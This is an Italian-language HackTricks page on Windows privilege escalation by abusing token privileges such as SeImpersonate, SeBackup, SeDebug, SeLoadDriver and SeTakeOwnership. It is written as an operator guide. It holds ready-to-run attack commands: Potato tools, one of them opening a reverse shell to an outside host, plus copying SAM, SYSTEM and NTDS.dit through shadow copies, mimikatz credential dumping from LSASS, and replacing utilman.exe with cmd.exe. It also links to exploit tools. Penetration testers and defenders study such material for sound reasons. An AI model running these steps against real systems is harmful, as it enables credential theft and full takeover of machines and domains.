# <span class="translation-source-anchor" id="abusing-tokens"></span>Abuso dei token

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>Token

Se **non sai cosa sono i token di accesso di Windows** , leggi questa pagina prima di continuare:


{{#ref}}
access-tokens.md
{{#endref}}

**Potresti riuscire a elevare i privilegi sfruttando i token che già possiedi.**

### SeImpersonatePrivilege

Questo privilegio consente a un processo di impersonare (ma non creare) un token quando può ottenere un handle per quel token. È possibile acquisire un token privilegiato da un servizio Windows (DCOM) inducendolo a eseguire l'autenticazione NTLM verso un exploit, consentendo così di eseguire un processo con privilegi SYSTEM.<sup>[[2]](#references)</sup> Questa tecnica può essere sfruttata con strumenti come [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (che richiede che WinRM sia disabilitato), [SweetPotato](https://github.com/CCob/SweetPotato) e [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

Un'applicazione web accessibile solo tramite loopback può costituire una pista separata per indurre una richiesta, se un utente locale può raggiungere un endpoint autenticato che effettua una richiesta a un URL scelto dal chiamante con un'identità più privilegiata. Esamina l'autorizzazione dell'endpoint e le restrizioni sugli URL, l'identità effettiva e il comportamento di autenticazione del client in uscita, nonché la possibilità che tale client raggiunga un listener controllato dall'utente con privilegi inferiori. La presenza di `SeImpersonatePrivilege` abilitato, di un listener IIS o di un parametro per recuperare un URL, da sola, non dimostra l'esistenza di un token privilegiato o di un percorso di escalation. Mantieni passiva questa verifica; non inviare richieste di coercizione durante l'enumerazione. Consulta la documentazione Microsoft sull'[impersonificazione del client](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) e sull'[identità del pool di applicazioni IIS](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities).

Note aggiornate per gli operatori:

- **JuicyPotato è obsoleto**: su Windows 10 1809+/Server 2019+, preferisci **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, oppure **PrintSpoofer** , a seconda della superficie RPC/COM ancora raggiungibile.
- Se hai compromesso un servizio eseguito come **`LOCAL SERVICE`** o **`NETWORK SERVICE`** e `whoami /priv` mostra un **token filtrato** privo di `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege`, ripristina prima il **set di privilegi predefinito** dell'account (ad esempio con **FullPowers**) e poi riprova con la famiglia Potato.<sup>[[3]](#references)</sup>
- Alcune fork più recenti sono più pratiche per gli operatori rispetto agli strumenti originali. Ad esempio, **SigmaPotato** aggiunge l'esecuzione tramite reflection/in memoria e la compatibilità con le versioni moderne di Windows, mentre **PrintNotifyPotato** sfrutta il servizio COM PrintNotify ed è spesso utile quando il percorso classico dello Spooler è disabilitato.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

È molto simile a **SeImpersonatePrivilege** e utilizza lo **stesso metodo** per ottenere un token privilegiato.\
Questo privilegio consente quindi di **assegnare un token primario** a un nuovo processo o a un processo sospeso. Con il token di impersonificazione privilegiato puoi derivare un token primario (DuplicateTokenEx).\
Con il token, puoi creare un **nuovo processo** con 'CreateProcessAsUser' oppure creare un processo sospeso e **impostare il token** (in generale, non puoi modificare il token primario di un processo in esecuzione).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Se hai abilitato questo token, puoi usare **KERB_S4U_LOGON** per ottenere un **token di impersonificazione** per qualsiasi altro utente senza conoscerne le credenziali, **aggiungere un gruppo arbitrario** (amministratori) al token, impostare il **livello di integrità** del token su «**medio**» e assegnare questo token al **thread corrente** (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Questo privilegio fa sì che il sistema **conceda l'accesso in lettura** a qualsiasi file (limitatamente alle operazioni di lettura). Viene utilizzato per **leggere dall'archivio del Registro di sistema gli hash delle password degli account Administrator locali** ; successivamente, è possibile usare strumenti come «**psexec**» o «**wmiexec**» con l'hash (tecnica Pass-the-Hash). Tuttavia, questa tecnica non funziona in due casi: quando l'account Administrator locale è disabilitato oppure quando un criterio rimuove i privilegi amministrativi dagli Administrator locali che si connettono da remoto.<sup>[[2]](#references)</sup>\
In pratica, il flusso di lavoro integrato più affidabile è di solito **VSS + `robocopy /b`**: crea/esponi una copia shadow, quindi copia `SAM`/`SYSTEM` o `NTDS.dit` in **modalità backup**, aggirando così le ACL dei file.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Puoi **abusare di questo privilegio** con:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- seguendo **IppSec** in [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- Oppure, come spiegato nella sezione **escalation dei privilegi con Backup Operators** di:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Questo privilegio consente l'**accesso in scrittura** a qualsiasi file di sistema, indipendentemente dall'elenco di controllo degli accessi (ACL) del file. Offre numerose possibilità di escalation, tra cui la possibilità di **modificare i servizi**, eseguire DLL Hijacking e impostare **debugger** tramite Image File Execution Options, oltre a varie altre tecniche.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege è un privilegio potente, particolarmente utile quando un utente può impersonare token, ma anche in assenza di SeImpersonatePrivilege. Questa capacità dipende dalla possibilità di impersonare un token che rappresenti lo stesso utente e il cui livello di integrità non superi quello del processo corrente.<sup>[[2]](#references)</sup>

**Punti chiave:**

- **Impersonificazione senza SeImpersonatePrivilege:** è possibile sfruttare SeCreateTokenPrivilege per un'escalation dei privilegi (EoP) impersonando token in condizioni specifiche.
- **Condizioni per l'impersonificazione dei token:** per impersonare correttamente, il token di destinazione deve appartenere allo stesso utente e avere un livello di integrità inferiore o uguale a quello del processo che tenta l'impersonificazione.
- **Creazione e modifica dei token di impersonificazione:** gli utenti possono creare un token di impersonificazione e potenziarlo aggiungendo il SID (identificatore di sicurezza) di un gruppo privilegiato.

### SeLoadDriverPrivilege

Questo privilegio consente a un processo di **caricare e scaricare driver di dispositivo** creando una voce nel Registro di sistema con valori specifici per `ImagePath` e `Type`. Poiché l'accesso diretto in scrittura a `HKLM` (HKEY_LOCAL_MACHINE) è limitato, è possibile usare `HKCU` (HKEY_CURRENT_USER). Tuttavia, è necessario un percorso specifico affinché il kernel riconosca la voce `HKCU` come configurazione di un driver.<sup>[[2]](#references)</sup>

L'uso offensivo moderno ricorre di solito a **BYOVD** (porta il tuo driver vulnerabile): carica un driver kernel **firmato ma vulnerabile** e poi usa i suoi IOCTL per disabilitare le protezioni o ottenere l'esecuzione di codice nel kernel. Tieni presente che nelle versioni recenti di Windows 11/Server, la **Microsoft vulnerable driver blocklist** e/o **HVCI/Memory Integrity** spesso compromettono le vecchie catene di exploit pubbliche, quindi gli esempi classici in stile `szkg64.sys` non sono più affidabili in ogni situazione.

Questo percorso è `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`, dove `<RID>` è l'identificatore relativo dell'utente corrente. In `HKCU` è necessario creare l'intero percorso e impostare due valori:<sup>[[2]](#references)</sup>

- `ImagePath`, ovvero il percorso del binario da eseguire
- `Type`, con valore `SERVICE_KERNEL_DRIVER` (`0x00000001`).

**Procedura:**

1. Accedi a `HKCU` invece che a `HKLM`, poiché l'accesso in scrittura è limitato.
2. Crea il percorso `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` in `HKCU`, dove `<RID>` rappresenta l'identificatore relativo dell'utente corrente.
3. Imposta `ImagePath` sul percorso di esecuzione del binario.
4. Imposta `Type` su `SERVICE_KERNEL_DRIVER` (`0x00000001`).

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Altri modi per sfruttare questo privilegio: [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

È simile a **SeRestorePrivilege**. La sua funzione principale consente a un processo di **assumere la proprietà di un oggetto**, evitando la necessità di un accesso discrezionale esplicito tramite la concessione dei diritti WRITE_OWNER. Il processo consiste prima nell'acquisire la proprietà della chiave del Registro di sistema interessata per poterla modificare, quindi nel modificare la DACL per consentire le operazioni di scrittura.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

Questo privilegio consente di **eseguire il debug di altri processi**, anche leggendo e scrivendo nella loro memoria. Con questo privilegio si possono adottare varie strategie di injection nella memoria, in grado di eludere la maggior parte degli antivirus e delle soluzioni di prevenzione delle intrusioni sugli host.<sup>[[2]](#references)</sup>

Nelle versioni moderne di Windows, ricorda che `SeDebugPrivilege` è di solito sufficiente per aprire **processi SYSTEM non protetti** e duplicarne i token, ma **non** garantisce di poter accedere a **LSASS**. Se **RunAsPPL / LSA Protection** è abilitato, i processi non protetti non possono leggere LSASS né iniettarvi codice, anche se è presente `SeDebugPrivilege`. In tal caso, ruba un token da un altro processo SYSTEM non PPL oppure ricorri a un bypass PPL/BYOVD, invece di presumere che `procdump` funzioni. Per un esempio completo di copia del token con `SeDebugPrivilege` + `SeImpersonatePrivilege`, consulta [questa pagina](sedebug-+-seimpersonate-copy-token.md).

#### <span class="translation-source-anchor" id="dump-memory"></span>Dump della memoria

Puoi usare [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) della [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) per **acquisire la memoria di un processo**. Nello specifico, questo può applicarsi al processo **Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)), responsabile della memorizzazione delle credenziali utente dopo che un utente ha effettuato correttamente l'accesso a un sistema.

Puoi quindi caricare questo dump in mimikatz per ottenere le password:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Potrebbe essere disponibile un dump LSASS leggibile salvato in precedenza, anche se l’account corrente non dispone dell’autorizzazione per acquisire il processo protetto in esecuzione. Considera un file dump o un archivio dal nome simile soltanto come un indizio: verifica l’accesso e il contenuto, quindi valuta se le credenziali eventualmente recuperate sono ancora valide e consentono di operare con privilegi superiori. I soli nomi dei file non dimostrano che un archivio contenga un dump né che le credenziali siano riutilizzabili.

#### <span class="translation-source-anchor" id="rce"></span>Esecuzione di codice remoto (RCE)

Se vuoi ottenere una shell `NT SYSTEM`, puoi usare:

- [**Exploit SeDebugPrivilege (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**PoC SeDebugPrivilege (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (script PowerShell)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Questo diritto (Eseguire attività di manutenzione dei volumi) può consentire operazioni privilegiate sui volumi, ma da solo non garantisce la possibilità di ottenere un handle leggibile del volume grezzo né un accesso arbitrario ai file. Contano anche gli ACL dei dispositivi, lo stato del token, la versione di Windows e l’operazione richiesta. Un’operazione di controllo dei volumi consentita potrebbe invece modificare gli ACL del file system; si tratta di un’azione che modifica i dati e può interessare l’intero volume. Su un host CA, l’abuso dei certificati richiede inoltre l’accesso a materiale utilizzabile della chiave privata, mentre per i file protetti da EFS è comunque necessaria una chiave di decrittografia o ripristino autorizzata. Consulta i prerequisiti dettagliati qui sotto.<sup>[[5]](#references)</sup>

Consulta le tecniche dettagliate e le misure di mitigazione:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Verifica i privilegi

```
whoami /priv
```

Di solito è possibile abilitare i **token visualizzati come Disabilitati** ; pertanto, spesso è possibile sfruttare sia i privilegi _Abilitati_ sia quelli _Disabilitati_ .

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Abilitare tutti i token

Se hai privilegi disabilitati, puoi usare lo script [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) per abilitare tutti i token:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Oppure lo **script** incorporato in questo [**articolo**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/).

## <span class="translation-source-anchor" id="table"></span>Tabella

Foglio di riferimento completo sui privilegi dei token disponibile su [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin); il riepilogo qui sotto elenca solo i metodi diretti per sfruttare il privilegio e ottenere una sessione di amministratore o leggere file sensibili.<sup>[[1]](#references)</sup>

| Privilegio                  | Impatto      | Strumento                    | Percorso di esecuzione                                                                                                                                                                                                                                                                                                                                     | Osservazioni                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Amministratore**_ | Strumento di terze parti          | _"Consentirebbe a un utente di impersonare token e ottenere privilegi di sistema NT utilizzando strumenti come potato.exe, rottenpotato.exe e juicypotato.exe"_                                                                                                                                                                                                      | Grazie ad [Aurélien Chalot](https://twitter.com/Defte_) per l'aggiornamento. Proverò presto a riformularlo in modo più simile a una ricetta.                                                                                                                                                                                         |
| **`SeBackup`**             | **Minaccia**  | _**Comandi integrati**_ | Leggere file sensibili con `robocopy /b` o con strumenti di copia dedicati compatibili con SeBackup.                                                                                                                                                                                                                                                                 | <p>- Ottimo per `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` e, talvolta, `%WINDIR%\MEMORY.DMP`.<br><br>- `robocopy` è pratico, ma i cmdlet/API SeBackup dedicati sono spesso più flessibili con i file bloccati o aperti.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Amministratore**_ | Strumento di terze parti          | Creare un token arbitrario, inclusi i diritti di amministratore locale, con `NtCreateToken`.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Amministratore**_ | **PowerShell**          | Duplicare un token SYSTEM **non PPL** o scaricare la memoria di un processo non protetto.                                                                                                                                                                                                                                                                 | <p>Il dump di LSASS viene comunemente bloccato se RunAsPPL/LSA Protection è abilitato.</p><p>Script disponibile su [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Amministratore**_ | Strumento di terze parti          | Usare la **famiglia Potato** / l'impersonificazione tramite named pipe per avviare SYSTEM (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato`, ecc.).                                                                                                                                                                                    | <p>Più pratico con account di servizio come IIS APPPOOL, MSSQL, attività pianificate o in qualsiasi contesto che disponga già di `SeImpersonatePrivilege`.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Amministratore**_ | Strumento di terze parti          | <p>1. Carica un driver del kernel firmato ma vulnerabile (BYOVD)<br>2. Usa gli IOCTL del driver per ottenere accesso R/W al kernel, disabilitare gli strumenti di sicurezza o ottenere privilegi SYSTEM<br><br>In alternativa, il privilegio può essere usato per scaricare i driver correlati alla sicurezza con il comando integrato `fltMC`, ad esempio `fltMC sysmondrv`</p>                     | <p>I driver pubblici meno recenti come `szkg64.sys` vengono sempre più spesso bloccati nelle versioni moderne di Windows dall'elenco di blocco dei driver vulnerabili / HVCI.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Amministratore**_ | **PowerShell**          | <p>1. Avvia PowerShell/ISE con il privilegio SeRestore presente.<br>2. Abilita il privilegio con <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>).<br>3. Rinomina utilman.exe in utilman.old<br>4. Rinomina cmd.exe in utilman.exe<br>5. Blocca la console e premi Win+U</p> | <p>L'attacco potrebbe essere rilevato da alcuni software antivirus.</p><p>Un metodo alternativo consiste nel sostituire i file binari dei servizi archiviati in "Program Files" usando lo stesso privilegio</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Amministratore**_ | _**Comandi integrati**_ | <p>1. `takeown.exe /f "%windir%\system32"`<br>2. `icacls.exe "%windir%\system32" /grant "%username%":F`<br>3. Rinomina cmd.exe in utilman.exe<br>4. Blocca la console e premi Win+U</p>                                                                                                                                       | <p>L'attacco potrebbe essere rilevato da alcuni software antivirus.</p><p>Un metodo alternativo consiste nel sostituire i file binari dei servizi archiviati in "Program Files" usando lo stesso privilegio.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Amministratore**_ | Strumento di terze parti          | <p>Manipola i token per ottenere i diritti di amministratore locale. Potrebbe essere necessario SeImpersonate.</p><p>Da verificare.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [gtworek/Priv2Admin - percorsi di exploit dai privilegi di Windows all'amministratore](https://github.com/gtworek/Priv2Admin)
- [2] [Abuso dei privilegi dei token per LPE](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Ridatemi i miei privilegi! per favore?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (`/b` la modalità di backup ignora i controlli ACL di file e cartelle)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Eseguire attività di manutenzione dei volumi (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → esfiltrazione della chiave CA → certificato Golden)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
